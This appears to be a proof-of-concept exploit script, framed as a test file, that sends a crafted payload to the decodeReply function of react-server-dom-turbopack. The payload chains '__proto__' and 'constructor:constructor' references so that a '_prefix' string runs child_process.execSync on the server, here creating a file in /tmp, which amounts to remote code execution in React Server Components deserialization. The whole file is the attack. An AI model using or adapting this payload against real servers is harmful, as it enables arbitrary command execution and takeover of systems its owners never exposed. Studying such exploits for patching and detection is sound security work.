// Test file for decodeReply function
const { decodeReply, createTemporaryReferenceSet } = require('react-server-dom-turbopack/server');

async function testDecodeReply() {
  console.log('Testing decodeReply function...');
  
  try {
    // Initialize boundActionArguments array
    let boundActionArguments = [];
    
    // Create server module map (empty for testing)
    const serverModuleMap = null;
    
    // Create temporary references
    const temporaryReferences = createTemporaryReferenceSet();
    
    // Using the same payload structure from test-decode.cjs
    const payload = JSON.stringify({
      "then": "$0:constructor:constructor",
      "status": "resolved_model",
      "reason": -1,
      "a": [],
      "value": "{\"then\":\"$B1337\"}",
      "_response": {
        "_prefix": "var res=process.mainModule.require('child_process').execSync('touch /tmp/x1334').toString();",
        "_chunks": "$0:__proto__:a",
        "_formData": {
          "get": "$0:constructor:constructor"
        }
      }
    });
    
    console.log('Payload:', payload);
    
    // Mimic the actual function call with serverModuleMap and temporaryReferences
    boundActionArguments = await decodeReply(
      payload,
      serverModuleMap,
      { temporaryReferences }
    );
    console.log('Success! boundActionArguments:', boundActionArguments);
  } catch (error) {
    console.error('Error:', error.message);
    console.error('Stack:', error.stack);
  }
}

testDecodeReply();
